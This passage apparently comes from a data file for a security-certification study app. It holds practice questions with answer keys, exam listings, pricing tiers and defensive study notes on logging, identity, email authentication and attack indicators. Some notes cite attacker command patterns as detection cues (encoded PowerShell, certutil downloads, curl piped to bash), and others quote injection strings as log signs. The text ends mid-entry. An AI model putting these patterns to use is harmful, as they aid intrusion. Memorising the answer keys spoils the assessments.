{"id":67,"question":"A software provider wants secure authentication and authorization that leverages existing identity controls in its customers' environments. Which should it implement?","options":{"A":"PAM","B":"SASE","C":"Federated SSO","D":"CASB"},"answer":["C"],"type":"single_choice","explanation":"Federation via SAML or OIDC trusts the customer's own identity provider."},
{"id":68,"question":"A malicious URL is tied to a required business process. The team restricts access via firewall and security group rules, enables extra monitoring, patches application servers, and notifies owners. Which best describes this?","options":{"A":"Patching solutions","B":"Configuration management","C":"Attack surface management","D":"Compensating controls"},"answer":["D"],"type":"single_choice","explanation":"Because the URL cannot be removed, layered alternative controls reduce risk."},
{"id":69,"question":"A SIEM alert fires. What should the analyst do first?","options":{"A":"Escalate to the help desk","B":"Perform triage to identify the risk","C":"Contact the incident coordinator about the vulnerability","D":"Begin remediation"},"answer":["B"],"type":"single_choice","explanation":"Triage validates and prioritizes the alert before escalation."},
{"id":70,"question":"Which activity occurs during the analysis phase of the incident response process?","options":{"A":"Reimaging","B":"Isolation","C":"Triage","D":"Writing the alert rule"},"answer":["C"],"type":"single_choice","explanation":"Triage assesses and prioritizes during analysis. Isolation is containment and reimaging is recovery."},
{"id":71,"question":"Which phase removes the attacker's access to corporate resources permanently?","options":{"A":"Containment","B":"Eradication","C":"Detection","D":"Recovery"},"answer":["B"],"type":"single_choice","explanation":"Eradication removes malware, persistence, and compromised accounts. Containment is temporary."},
{"id":72,"question":"An after action report includes raw event logs from several compromised systems over multiple days, but patient zero cannot be identified. What should the analyst do?","options":{"A":"Isolate the compromised systems","B":"Enable monitoring on the compromised systems","C":"Establish an accurate timeline of events across systems","D":"Perform reverse composition analysis on malware"},"answer":["C"],"type":"single_choice","explanation":"Correlating logs on a common timeline reveals the earliest compromise."},
{"id":73,"question":"A server is hardened to allow only TLS 1.2 and 1.3 with AEAD cipher suites. Clients now report ERR_SSL_VERSION_OR_CIPHER_MISMATCH. Which client configuration is the most likely root cause?","options":{"A":"The client tests perfect forward secrecy","B":"The client uses ECDHE key exchange","C":"The client offers only RC4","D":"The client uses AES-256-GCM"},"answer":["C"],"type":"single_choice","explanation":"RC4 is deprecated and unsupported in TLS 1.3 and modern TLS 1.2 configurations. ECDHE and AES-GCM are supported."}
],  icon: CheckCircle,

  },
  {
    id: "sy0-701-crypto",
    code: "SY0-701",
    level: "Associate",
    title: "Security+ Cryptography Challenge",
    description:
      "Test encryption standards, PKI concepts, certificate management, and secure communications.",
    access: "Pro",
    items: 65,
    timeCap: 85,
    targetPass: 750,
    maxScore: 900,
    domains: ["Cryptography", "PKI", "Certificates", "Secure Protocols"],
    icon: CheckCircle,
  },
  {
    id: "sy0-701-iam",
    code: "SY0-701",
    level: "Associate",
    title: "Security+ Identity & Access Control Exam",
    description:
      "Measure knowledge of authentication methods, authorization models, MFA, and privilege management.",
    access: "Pro",
    items: 75,
    timeCap: 95,
    targetPass: 750,
    maxScore: 900,
    domains: [
      "Identity Management",
      "Access Control",
      "Federation",
      "Authentication",
    ],
    icon: CheckCircle,
  },
];

export interface PricingTier {
  id: string;
  tier: string;
  name: string;
  description: string;
  price: string;
  billing: string;
  currency?: string;
  badge?: string;
  passRate?: string;
  isPopular?: boolean;
  isCurrentPlan?: boolean;
  features: string[];
  buttonLabel: string;
  buttonAction: string;
}

export const pricingTiers: PricingTier[] = [
  {
    id: "personal",
    tier: "PERSONAL",
    name: "Personal",
    description:
      "Perfect for students just starting their certification prep.",
    price: "R0",
    billing: "free forever",
    features: [
      "1 practice exam",
      "3 PBQ simulations",
      "Study notes for 2 domains",
      "Study material for 2 domains",
      "Exam attempts history",
      "Calendar access",
    ],
    buttonLabel: "START FREE",
    buttonAction: "subscribe",
  },
  {
    id: "student",
    tier: "STUDENT",
    name: "Student Pro",
    description:
      "Complete exam prep with all study materials.",
    price: "R149",
    billing: "/ month",
    isPopular: true,
    features: [
      "3 practice exams",
      "7 PBQ simulations",
      "Study notes for all 4 domains",
      "Study material for all 4 domains",
      "Complete exam attempts tracking",
      "Full calendar and progress tracking",
      "Performance analytics dashboard",
    ],
    buttonLabel: "GET STUDENT PRO",
    buttonAction: "subscribe",
  },
  {
    id: "premium",
    tier: "PREMIUM",
    name: "Premium",
    description:
      "Ultimate exam prep with future course updates included.",
    price: "R299",
    billing: "/ month",
    features: [
      "Unlimited practice exams",
      "Unlimited PBQ simulations",
      "Study notes for all 4 domains",
      "Study material for all 4 domains",
      "Advanced exam attempts tracking and analysis",
      "Full calendar and progress tracking",
      "Detailed performance analytics dashboard",
      "Full access to all current materials while subscribed",
      "Automatic access to all future updates and new materials",
    ],
    buttonLabel: "GET PREMIUM",
    buttonAction: "subscribe",
  },
];

export interface NoteSection {
  heading: string;
  explain?: string;
  points: string[];
  remember?: string;
  examTip?: string;
}

export interface GlossaryItem {
  term: string;
  meaning: string;
}

export interface StudyNote {
  id: string;
  title: string;
  domain: string;
  domainName: string;
  module: string;
  moduleName: string;
  description: string;
  lastUpdated: string;
  access: "Free" | "Premium";
  icon: LucideIcon;
  estimatedTime: string;
  sections?: NoteSection[];
  quickReview?: string[];
  glossary?: GlossaryItem[];
}

export const studyNotes: StudyNote[] = [


  // ===================== DOMAIN 1.0 SECURITY OPERATIONS (34%) =====================
  {
    id: "domain-1-1",
    title: "System and Network Architecture",
    domain: "Domain 1.0",
    domainName: "Security Operations",
    module: "1.1",
    moduleName: "System and Network Architecture",
    description:
      "Logging, operating systems, infrastructure architecture, device management, zero trust and SASE, IAM, encryption, data protection and critical infrastructure.",
    lastUpdated: "2026-10-19",
    access: "Free",
    icon: Network,
    estimatedTime: "90 minutes",
    sections: [
      {
        heading: "Logging Concepts",
        explain:
          "Logs are the evidence trail of every investigation. If the logs are missing, wrong, or untrustworthy, you cannot prove what happened.",
        points: [
          "Ingestion: Collecting logs from devices, applications, and systems and sending them to a central location (such as a SIEM) for monitoring and analysis.",
          "Configuration: Choosing what events to record, the log level (for example error vs debug), and where logs are stored. Too little logging hides attacks; too much creates noise and cost.",
          "Integrity and security: Making sure logs cannot be altered, deleted, or read by unauthorized users. Common controls are forwarding logs to a remote collector, restricting access, and hashing or write-once storage.",
          "Time synchronization: Keeping all systems on one accurate time source (NTP, usually in UTC) so timestamps from different systems can be lined up into one timeline.",
          "Retention: How long logs are kept before they are archived or deleted. It is driven by business needs and regulation (for example PCI DSS expects 12 months of history, with the latest 3 months immediately available).",
        ],
        remember:
          "Logs are a security camera system: collect the footage (ingestion), choose what each camera records (configuration), lock the tapes away (integrity), stamp the correct time on them (time sync), and keep the tapes long enough (retention).",
        examTip:
          "Match the PROBLEM to the keyword. Events from two servers will not line up in a timeline = time synchronization (NTP). An attacker cleared the logs on the compromised host and evidence is gone = integrity (the fix is sending logs off-host to a SIEM in real time). Auditor asks for 10-month-old logs and they are deleted = retention. No visibility into what a service did = configuration (the right events were never enabled).",
      },
      {
        heading: "Operating System Concepts",
        explain:
          "To spot something abnormal, you must know what normal looks like. This section covers how a hardened OS is set up and which files and processes matter most.",
        points: [
          "System hardening: Reducing attack surface by disabling unused services and ports, removing default accounts, applying patches, enforcing least privilege, and following a baseline such as a CIS Benchmark.",
          "File structure: Windows keeps the OS in C:\\Windows, programs in C:\\Program Files, and user data in C:\\Users. Linux uses one tree starting at / with /etc (configuration), /var/log (logs), /home (users), and /tmp (temporary, writable by everyone).",
          "Critical files (Windows): the registry, the SAM database (local password hashes), NTDS.dit (all domain password hashes, on domain controllers), and the hosts file (local name resolution).",
          "Critical files (Linux): /etc/passwd (accounts), /etc/shadow (password hashes), /etc/sudoers (who can run commands as root), /etc/hosts, and ~/.ssh/authorized_keys (keys that can log in without a password).",
          "System processes: Background programs the OS needs. Windows examples are svchost.exe, lsass.exe (handles logins), winlogon.exe, and explorer.exe. Linux examples are systemd (PID 1), cron (scheduled jobs), and sshd (remote login).",
        ],
        remember:
          "An OS is a house. Hardening = locking doors and windows. File structure = the floor plan. Critical files = the safe. Processes = the people who live there. You must know who normally lives there to spot the intruder.",
        examTip:
          "Spot a fake process with three checks: wrong NAME (svch0st.exe with a zero), wrong LOCATION (svchost.exe running from C:\\Users\\Public or Temp), or wrong PARENT (winword.exe launching powershell.exe). Any one is suspicious. An unknown program reading lsass.exe memory = credential dumping. A new key added to authorized_keys or a new line in /etc/passwd = persistence. A world-writable /tmp is a normal place for attackers to drop tools.",
      },
      {
        heading: "Infrastructure and System Architecture Concepts",
        explain:
          "Modern systems run in the cloud, in virtual machines, and in containers. Each has different isolation, speed, and security responsibilities.",
        points: [
          "Cloud native: Applications built for the cloud from the start, often as microservices, containers, or serverless functions. Security follows the shared responsibility model: the provider secures the cloud itself, the customer secures their data, identities, and configuration.",
          "Virtualization: A hypervisor runs multiple virtual machines (VMs) on one physical host. Each VM has its own full operating system, so isolation is strong. Risks are VM escape (breaking out to the hypervisor) and VM sprawl (forgotten, unpatched VMs).",
          "Containerization: Applications and their dependencies are packaged into lightweight containers (Docker, orchestrated by Kubernetes). Containers share the host kernel, so they are lighter and faster than VMs but isolated less strongly. Risks are vulnerable images and exposed secrets.",
          "Application Programming Interfaces (APIs): Mechanisms that let applications exchange data (often REST with JSON). Typical risks are missing authentication, leaked API keys, no rate limiting, and returning more data than needed.",
        ],
        remember:
          "A VM is a separate house with its own foundation (own OS). A container is an apartment in a shared building (shared kernel). Cloud native = designed for the cloud from day one. An API is a waiter carrying orders between you and the kitchen: if the waiter will serve anybody, anything, anytime, you have a problem.",
        examTip:
          "Stronger isolation = VM. Lighter, faster, and shares the host kernel = container. A leaked API key in a public repo or an API that answers without logging in = API security problem (fixes: strong authentication, rate limiting, API gateway, key rotation). 'Who is responsible for patching the guest OS in IaaS' = the customer; in SaaS = the provider.",
      },
      {
        heading: "Device Management Concepts",
        explain:
          "Organizations must control both mobile devices and traditional endpoints. Management (setting the rules) is different from detection (watching for attacks).",
        points: [
          "Mobile: Managing smartphones and tablets with Mobile Device Management (MDM) or Unified Endpoint Management (UEM). Typical controls are enforced passcodes, encryption, app restrictions, containerized work data, and remote lock or wipe. Ownership models include BYOD (personal device) and COPE (company-owned, personally enabled).",
          "Endpoint: Any laptop, desktop, server, or mobile device on the network. Management covers patching, configuration baselines, application allow-listing, and disk encryption. Protection adds antivirus and EDR (which detects and responds to attacks on the endpoint).",
        ],
        remember:
          "MDM is the rulebook and remote control for the phone (lock it, encrypt it, wipe it). EDR is the bodyguard on the laptop (watch behavior, isolate it). Management sets the rules; EDR watches for rule-breakers.",
        examTip:
          "Lost or stolen phone = remote wipe through MDM. Employees use personal phones for work and the company wants to separate work data = BYOD with a managed container. Suspicious behavior on a laptop or server and you need to isolate it = EDR. 'Only approved programs may run' = application allow-listing. Do not pick EDR for 'enforce a passcode policy'; that is MDM or UEM.",
      },
      {
        heading: "Network Architecture Concepts",
        explain:
          "Network design decides how far an attacker can move after getting in. Modern designs stop trusting the network location and verify every request.",
        points: [
          "Zero Trust Network Architecture (ZTNA): No user or device is trusted by default, even inside the network. Every request is verified using identity, device health, and context, and access is limited to what is needed. Microsegmentation is a common technique. The CompTIA acronym list also expands ZTNA as Zero Trust Network Access.",
          "Secure Access Service Edge (SASE): A cloud-delivered service that combines networking (SD-WAN) with security functions such as a secure web gateway (SWG), cloud access security broker (CASB), firewall as a service (FWaaS), and ZTNA. It gives remote users and branch offices the same protection everywhere.",
          "Hybrid cloud: A mix of on-premises infrastructure and public and/or private cloud. Security challenges are consistent policy, visibility across both, and secure connections between them.",
          "Segmentation and SDN: Segmentation splits a network into zones so a breach cannot spread freely. Software-Defined Networking (SDN) separates the control plane from the data plane so network rules can be changed centrally by software.",
        ],
        remember:
          "Zero Trust is a guard who checks your ID at every door, not just the front gate. SASE is networking and security delivered from the cloud as one package. Hybrid cloud is part of your setup in your own building and part in a rented one.",
        examTip:
          "'Never trust, always verify', 'assume breach', or 'microsegmentation' = Zero Trust. Remote workers and branch offices needing identical security without sending traffic back to HQ = SASE. 'Some servers stay in our data center, others run in AWS' = hybrid cloud. Attacker moved laterally from one workstation to a database server = the fix is segmentation.",
      },
      {
        heading: "Authentication and Authorization Methods",
        explain:
          "Authentication proves who you are. Authorization decides what you may do afterward. Many exam questions test whether you can tell them apart.",
        points: [
          "Authentication factors: Something you know (password, PIN), something you have (token, phone, smart card), something you are (fingerprint, face), and somewhere you are (location). Multifactor authentication (MFA) needs two or more DIFFERENT categories.",
          "Single sign-on (SSO): One login gives access to many applications. It reduces password fatigue but makes the SSO account a high-value target.",
          "SAML: An XML-based standard that lets an identity provider tell an application that a user has been authenticated. Common for enterprise SSO.",
          "OAuth 2.0 and OpenID Connect: OAuth is for AUTHORIZATION (an app gets limited access to your data using a token, without your password). OpenID Connect is a layer on top of OAuth that adds AUTHENTICATION (it tells the app who you are).",
          "Kerberos: A ticket-based authentication protocol used by Active Directory. Related attacks are pass-the-ticket and Kerberoasting.",
          "Authorization models: Role-based access control (RBAC) gives permissions by job role. Attribute-based access control (ABAC) decides using attributes such as department, device, time, or location. Least privilege means giving only the access needed.",
        ],
        remember:
          "AuthN = 'Who are you?' (show your passport). AuthZ = 'What are you allowed to do here?' (the visa rules). MFA = two different kinds of proof, such as a passport plus a fingerprint, not two passports.",
        examTip:
          "A password plus a security question is NOT MFA (both are 'something you know'). 'Let an app read my calendar without giving it my password' = OAuth. 'Log in once and open all company apps' = SSO (SAML or OpenID Connect). Permissions based on job title = RBAC; based on attributes like time and device = ABAC. Logging in is authentication; what you can open afterward is authorization.",
      },
      {
        heading: "Privileged Access Management and Secrets Management",
        explain:
          "Admin accounts and secrets such as passwords and API keys are the most valuable things an attacker can steal, so they need extra protection.",
        points: [
          "Privileged Access Management (PAM): Controls and monitors accounts with elevated rights. Common features are a password vault with check-out, just-in-time (temporary) access, session recording, and approval workflows.",
          "Secrets management: Securely storing, distributing, and rotating secrets such as passwords, API keys, tokens, certificates, and encryption keys in a vault instead of in code or configuration files.",
          "Common failures: Hard-coded credentials in source code, secrets committed to public repositories, shared admin passwords, and secrets that are never rotated.",
        ],
        remember:
          "PAM is a bodyguard and a logbook for the admin accounts: you must sign for the master key, someone watches you use it, and you hand it back. Secrets belong in a vault, never taped to the code.",
        examTip:
          "A password or API key found in a GitHub repository or script = secrets management failure (move it to a vault, rotate the exposed key immediately). An administrator account being misused, or admins who need power only for a short task = PAM with just-in-time access and session recording. Rotating a leaked key is mandatory even after you delete the commit, because it is already in the history.",
      },
      {
        heading: "Encryption Techniques",
        explain:
          "Encryption protects confidentiality, hashing protects integrity, and digital signatures prove who sent something. Picking the right one for the need is the skill tested.",
        points: [
          "Symmetric encryption: One shared key encrypts and decrypts. It is fast and used for large amounts of data (AES). The challenge is sharing the key safely.",
          "Asymmetric encryption: A public and private key pair. What one key encrypts, only the other decrypts (RSA, ECC). It is slower and used for key exchange and signatures.",
          "Hashing: A one-way function that produces a fixed-length fingerprint (SHA-256). It cannot be reversed and is used to check integrity. MD5 and SHA-1 are considered weak.",
          "Digital signature: A hash signed with the sender's private key. Anyone can verify it with the public key, which proves integrity, authenticity, and non-repudiation.",
        ],
        remember:
          "Symmetric = one key, like a house key you copy for a friend. Asymmetric = a public padlock anyone can snap shut, but only your private key opens it. Hash = a fingerprint: you can compare it, but you can never turn it back into the person.",
        examTip:
          "Encrypt lots of data quickly = symmetric (AES). Exchange keys or sign something = asymmetric (RSA, ECC). Prove a file was not changed = hash (SHA-256). Prove WHO sent a message and that it was not altered = digital signature (signed with the PRIVATE key). 'Decrypt a hash' is always a wrong answer. To send a confidential message to Bob, encrypt with Bob's PUBLIC key.",
      },
      {
        heading: "PKI, TLS, and Data States",
        explain:
          "Public key infrastructure and TLS make asymmetric encryption usable on the internet. Data must be protected in all three of its states.",
        points: [
          "Public Key Infrastructure (PKI): The system of certificate authorities (CAs), digital certificates, and revocation that proves a public key belongs to a specific owner. Revoked certificates are listed in a CRL or checked by OCSP.",
          "TLS and SSL: TLS secures data in transit (HTTPS). It uses asymmetric encryption to agree on a session key, then symmetric encryption for the data. SSL is the old, insecure predecessor; use TLS 1.2 or 1.3.",
          "Data at rest: Stored data (disk, database, backup), protected with full-disk or database encryption.",
          "Data in transit: Data moving across a network, protected with TLS, VPN, or SSH.",
          "Data in use: Data being processed in memory. It is the hardest to protect and relies on access control and secure enclaves.",
        ],
        remember:
          "PKI is the passport office: a trusted authority vouches that this public key really belongs to this website. TLS is the sealed armored truck for data on the road; disk encryption is the safe for data in the warehouse.",
        examTip:
          "Browser shows a certificate warning = expired, self-signed, wrong name, or untrusted CA. Stolen laptop with encrypted disk = data at rest protected. Sniffing on public Wi-Fi defeated by HTTPS = data in transit. A compromised private key means the certificate must be revoked and replaced. Questions about 'SSL' on the exam usually mean the old protocol is the problem; the answer is TLS.",
      },
      {
        heading: "Data Protection Concepts",
        explain:
          "You cannot protect data you have not identified. Data protection starts with knowing what data you have and how sensitive it is.",
        points: [
          "Classification: Labeling data by sensitivity (for example public, internal, confidential, restricted) so stronger controls go to more sensitive data. It includes Personally Identifiable Information (PII).",
          "Data Loss Prevention (DLP): Tools that detect and block sensitive data leaving through email, USB, cloud uploads, or printing.",
          "Masking: Hiding part of a value (for example ****-****-****-1234) so users see only what they need.",
          "Tokenization: Replacing a sensitive value with a random stand-in token. The real value is stored in a separate secure vault.",
          "Backups and availability: Regular tested backups protect against ransomware and failure. Data protection covers confidentiality, integrity, and availability.",
        ],
        remember:
          "Label it, lock it, watch it. Classification = the label. Encryption and access control = the lock. DLP = the camera at the exit. Masking = blurring the number on the screen. Tokenization = swapping the real card for a casino chip.",
        examTip:
          "Sensitive data leaving by email, USB, or cloud upload = DLP. Deciding how strongly to protect something = classification. Developers need realistic test data without real customer values = masking or tokenization. A payment system that should never store real card numbers = tokenization. Masking changes what is displayed; tokenization changes what is stored.",
      },
      {
        heading: "Critical Infrastructure Concepts",
        explain:
          "Power, water, and manufacturing run on specialized systems where a security action can cause physical harm. Safety and uptime come before everything else.",
        points: [
          "Operational Technology (OT): Hardware and software that monitors and controls physical equipment such as valves, motors, and sensors.",
          "Industrial Control System (ICS): Systems that automate industrial processes. Typical parts are PLCs (controllers), HMIs (operator screens), and sensors and actuators.",
          "Supervisory Control and Data Acquisition (SCADA): A type of ICS that collects data from remote sites and gives central monitoring and control (for example a pipeline or power grid).",
          "Security approach: Segment OT from IT, monitor passively, restrict remote access, and test patches carefully. Many OT devices are legacy, cannot be patched often, and use protocols without authentication (such as Modbus).",
        ],
        remember:
          "OT is the big umbrella, ICS sits under it, and SCADA is an ICS that watches over remote sites. In OT, safety and uptime beat everything: a patch that crashes a power plant is worse than a delay.",
        examTip:
          "Water, power, pipeline, or factory scenario = availability and safety first. Safe answers: segment OT from IT, passive monitoring, strict remote access. Be wary of answers that suggest active scanning, rebooting, or rushing patches on live OT systems. 'Central control of remote field sites' = SCADA. 'Controller running the production line' = PLC.",
      },
    ],
  },
  {
    id: "domain-1-2",
    title: "Analyzing Indicators of Malicious Activity",
    domain: "Domain 1.0",
    domainName: "Security Operations",
    module: "1.2",
    moduleName: "Indicators of Malicious Activity",
    description:
      "Network, host, application, cloud, identity, and email indicators, plus social engineering such as typosquatting and business email compromise.",
    lastUpdated: "2026-10-19",
    access: "Free",
    icon: Search,
    estimatedTime: "85 minutes",
    sections: [
      {
        heading: "Network-related Indicators",
        explain:
          "Attackers must communicate over the network, which leaves traces. Knowing normal traffic is how you spot the abnormal.",
        points: [
          "Rogue devices: Unauthorized devices on the network (an unknown laptop, a hidden Wi-Fi access point, a Raspberry Pi) that can steal data or give an attacker a foothold.",
          "Enumeration: Gathering details about targets, such as live hosts, open ports, running services, users, and shares. Port scanning finds what is open; enumeration extracts what is behind it.",
          "Anomalous activity: Unusual traffic such as sudden spikes, odd hours, new destinations, or beaconing (connections to the same outside address at regular intervals, a sign of command and control).",
          "Activity on unexpected ports: Traffic on ports the organization does not normally use, or a known protocol on the wrong port (for example SSH on port 443 or DNS tunneling data).",
        ],
        remember:
          "A burglar casing a neighborhood: enumeration = knocking on every door and checking every window. A rogue device = a stranger who slipped inside the gate. An unexpected port = a back door nobody knew existed. Beaconing = the burglar's lookout calling home every 60 seconds.",
        examTip:
          "One host touching many ports, or many hosts in a short time = scanning or enumeration. Unknown MAC address or device on the VLAN = rogue device. Equal-interval connections to an external IP = beaconing (C2). Huge outbound transfer at 3 AM = possible exfiltration. A protocol on a non-standard port (SSH on 443) = evasion or tunneling.",
      },
      {
        heading: "Host-related Indicators: Resource Use and Unauthorized Software",
        explain:
          "Malware has to run on a host, so it consumes resources and installs things. These are often the first visible signs.",
        points: [
          "Resource consumption: Unexplained high CPU, memory, disk, or network use, often from cryptominers, botnet clients, or ransomware.",
          "Unauthorized software: Programs installed without approval, such as remote access tools, cracked software, or password crackers, which may carry malware or break policy.",
          "Anomalous activity: Unexpected crashes, slowdowns, new startup items, or users doing things outside their normal pattern.",
        ],
        remember:
          "Think of a house where the electricity meter is spinning but nobody is home: something is running in the background. Software you did not install is a stranger's furniture in your living room.",
        examTip:
          "Unexplained 100% CPU with no user activity = cryptominer. A remote administration tool nobody approved = unauthorized software (possible persistence). A server suddenly uploading gigabytes = check for exfiltration. First step on an unexplained high-CPU host: identify the process, its location, and its parent.",
      },
      {
        heading: "Host-related Indicators: Suspicious Processes and LOLBins",
        explain:
          "Smart attackers avoid bringing their own tools. They abuse legitimate system programs so nothing looks foreign.",
        points: [
          "Suspicious or rogue processes: Processes with a strange name, wrong location, odd parent, unusual network connections, or no digital signature.",
          "Living Off the Land Binaries (LOLBins) and scripts: Legitimate tools such as PowerShell, cmd, certutil, mshta, rundll32, wmic, and bash that attackers abuse to download, run, or hide malicious code.",
          "Telltale usage: powershell -enc (Base64-encoded command), -WindowStyle Hidden, certutil -urlcache (download a file), mshta or rundll32 loading remote content, and curl or wget piped into bash.",
        ],
        remember:
          "LOLBins = a burglar using your own ladder and crowbar, so nothing looks foreign. The tool is legitimate; the BEHAVIOR is the clue. Winword starting PowerShell is like a receptionist suddenly cracking the safe.",
        examTip:
          "Do not look for 'malware files'; look for odd behavior of normal tools. PowerShell with -enc and a hidden window = obfuscated, likely malicious. certutil downloading from the internet = LOLBin abuse. Word or Excel as the parent of cmd or PowerShell = macro-based attack. The defense is behavioral detection (EDR, command-line logging), not file hashes.",
      },
      {
        heading: "Host-related Indicators: File Changes, Exfiltration, and Configuration",
        explain:
          "Attackers eventually change files, steal data, and weaken protections. These changes are strong evidence of compromise.",
        points: [
          "File system changes: Unexpected creation, deletion, modification, or encryption of files, such as mass renaming with a new extension, new files in system folders, or changed system binaries.",
          "Data exfiltration: Unauthorized transfer of data out of the organization, often a large archive (zip, rar) created and then uploaded to an external or cloud location.",
          "Unauthorized configuration changes: Security settings changed without approval, such as antivirus or firewall disabled, new local administrators, changed registry run keys, or new scheduled tasks.",
        ],
        remember:
          "A thief who first disables the alarm (configuration), then packs the valuables into a box (archive), then carries the box out the door (exfiltration). Mass file renames are the vandal who spray-paints everything on the way out (ransomware).",
        examTip:
          "Thousands of files renamed to a new extension in minutes = ransomware. Large archive created, then big outbound upload to an unknown IP = exfiltration. Antivirus or logging suddenly disabled = defense evasion (unauthorized configuration). New scheduled task or run-key entry = persistence. Changed critical system file = check integrity with hashes or file integrity monitoring.",
      },
      {
        heading: "Application-related Indicators",
        explain:
          "Applications are a common target. Indicators show up in app logs, error rates, and unusual transactions.",
        points: [
          "Service disruption: The application becomes slow or unavailable because of denial of service, resource exhaustion, malware, or unauthorized changes.",
          "Anomalous activity: Unexpected errors, odd queries, unusual input in logs, unknown accounts created in the app, spikes in API calls, or transactions that do not fit normal behavior.",
        ],
        remember:
          "A shop: service disruption = the doors are jammed and customers are locked out. Anomalous activity = the cash register doing things nobody told it to do, like odd refunds at 3 AM.",
        examTip:
          "App suddenly slow or down with a flood of requests from many sources = DoS. Odd characters in input fields such as ' OR 1=1 or <script> in the logs = injection attempt (SQLi or XSS). New admin account created inside the app, or abnormal API call volume = application anomaly; check the application logs first.",
      },
      {
        heading: "Cloud-related Indicators",
        explain:
          "Cloud attackers want your resources and your keys. The audit log and the bill are the first places to look.",
        points: [
          "Anomalous activity: Unexpected logins, API calls from unusual locations, resources created in regions you never use, or changes to permissions and logging settings.",
          "Resource compromise: Cloud virtual machines, storage, or databases controlled by an unauthorized party. Examples are cryptomining VMs, a storage bucket made public, or stolen access keys.",
          "Where to look: Cloud audit logs (for example AWS CloudTrail, Azure Activity Log), billing alerts, and identity logs.",
        ],
        remember:
          "A stolen company credit card: you notice strange purchases in countries you never use and a bill that suddenly jumps. The audit log is the card statement that tells on the thief.",
        examTip:
          "New VMs in an unused region plus a cost spike = cryptomining on compromised cloud resources. Storage bucket suddenly public = misconfiguration or compromise. API calls from leaked access keys from an unusual location = compromised credentials (rotate the keys, review CloudTrail). Attacker disabling logging = defense evasion.",
      },
      {
        heading: "Social Engineering Attacks",
        explain:
          "Social engineering attacks target people, not systems. These two tricks make a fake link look real.",
        points: [
          "Typosquatting: Registering a domain that looks like a real one with a small change (rnicrosoft.com uses 'rn' instead of 'm', or goggle.com), to catch typing mistakes or fool readers.",
          "URL shorteners: Services (such as bit.ly) that hide the real destination of a link. Attackers use them to bypass filters and hide malicious sites.",
          "Checks: Inspect the domain carefully, expand the short link in a safe tool, and check the domain age with WHOIS. A domain registered days ago is a red flag.",
        ],
        remember:
          "Typosquatting = a fake shop sign with one letter changed. A URL shortener = a wrapped gift box: you cannot see what is inside until you open it. Look before you click.",
        examTip:
          "A domain one character off from a real brand = typosquatting. A short link in an unexpected email = expand it safely and check the destination before opening. A very new domain mimicking your company = typosquatting or phishing infrastructure (WHOIS creation date). Do not open the link yourself to 'see what happens'; use a sandbox or reputation tool.",
      },
      {
        heading: "Identity-based Indicators",
        explain:
          "Attackers log in rather than break in. Compromised accounts leave patterns in authentication logs.",
        points: [
          "IAM account compromise: An attacker takes over an identity and uses it for unauthorized actions. Signs include new MFA devices, forwarding rules, new access keys, and permission changes.",
          "Unauthorized access: A user reaching systems or data outside their job role, or using access at odd times.",
          "Impossible travel: The same account logs in from two locations too far apart for the time between them.",
          "Related attack patterns: Brute force (many passwords against one account), password spraying (one common password against many accounts), credential stuffing (leaked username and password pairs), and MFA fatigue (repeated push prompts until the user approves).",
        ],
        remember:
          "Impossible travel = your card is swiped in New York and ten minutes later in Tokyo. Nobody flies that fast, so one swipe is a thief. Spraying = trying one key on every door; brute force = trying every key on one door.",
        examTip:
          "Two logins from distant countries minutes apart = impossible travel. Many accounts each with one failed attempt from one IP = password spraying (it avoids lockouts). Many attempts on one account = brute force. Many MFA prompts the user did not start = MFA fatigue. User opening data outside their role = unauthorized access or privilege abuse. Response: reset credentials, revoke sessions, review recent activity.",
      },
      {
        heading: "Email-related Attacks: Business Email Compromise",
        explain:
          "BEC steals money using trust, not malware. There is often no malicious link or attachment to detect.",
        points: [
          "Business Email Compromise (BEC): An attacker impersonates an executive, vendor, or trusted contact (by spoofing or by using a compromised mailbox) to trick staff into sending money or sensitive data.",
          "Common forms: CEO fraud (urgent payment request), vendor bank-detail change, payroll diversion, and gift-card requests.",
          "Warning signs: Urgency and secrecy, a reply-to address that differs from the sender, a look-alike domain, and a request to bypass normal approval.",
        ],
        remember:
          "BEC is a con artist wearing your boss's face. There is no virus and no bad link, just a believable request like 'Wire the payment today, I am in a meeting.' The weapon is trust and urgency.",
        examTip:
          "Urgent payment request from an 'executive', or a vendor suddenly changing bank details = BEC. No attachment or link involved, so antivirus will not catch it; the best defense is verifying by a second channel (phone call to a known number) and a payment approval process. Check the header: reply-to mismatch and failed SPF, DKIM, or DMARC support spoofing.",
      },
      {
        heading: "Email Authentication: SPF, DKIM, and DMARC",
        explain:
          "These three DNS-based checks help receiving servers decide whether an email really came from the domain it claims.",
        points: [
          "Sender Policy Framework (SPF): A DNS record listing the mail servers allowed to send for a domain. The receiver checks the sending server's IP against it.",
          "DomainKeys Identified Mail (DKIM): The sending server signs the message with a private key; the receiver verifies the signature with the public key in DNS. It proves the message was not altered and came from an authorized system.",
          "Domain-based Message Authentication, Reporting, and Conformance (DMARC): A policy that tells receivers what to do when SPF or DKIM fail (none, quarantine, reject) and sends reports back to the domain owner.",
        ],
        remember:
          "SPF = the guest list at the door (is this server allowed to send for us?). DKIM = a wax seal on the envelope (was it tampered with, and is it really ours?). DMARC = the rule for the bouncer: what to do with guests who fail the list or the seal.",
        examTip:
          "'Which server is allowed to send mail for the domain' = SPF. 'Verify the message was not changed using a signature' = DKIM. 'Tell receivers to reject spoofed mail and send reports' = DMARC. Email header shows spf=fail, dkim=fail, dmarc=fail = likely spoofed. Check these results in the header or with MXToolbox.",
      },
    ],
  },
  {
    id: "domain-1-3",
    title: "Tools to Determine Malicious Activity",
    domain: "Domain 1.0",
    domainName: "Security Operations",
    module: "1.3",
    moduleName: "Security Tools and Scripting",
    description:
      "CyberChef, Wireshark, Snort, Suricata, Zeek, SIEM, threat-intelligence platforms, EDR/XDR, reputation lookups, sandboxes, YARA, regex, file formats, and scripting languages.",
    lastUpdated: "2026-10-19",
    access: "Free",
    icon: Wrench,
    estimatedTime: "90 minutes",
    sections: [
      {
        heading: "Decoding and Parsing",
        explain:
          "Attackers hide commands and data by encoding them. Decoding tools turn scrambled text back into something you can read.",
        points: [
          "CyberChef: A web-based tool to decode, encode, decrypt, convert, and analyze data using 'recipes' without writing code. Common operations are From Base64, From Hex, URL Decode, and Magic (auto-detect).",
          "Encoding vs encryption: Encoding (Base64, hex) only changes format and needs no key. Encryption needs a key.",
        ],
        remember:
          "CyberChef is a translator for secret messages. Attackers hide commands in scrambled text such as Base64, and CyberChef turns it back into plain words you can read.",
        examTip:
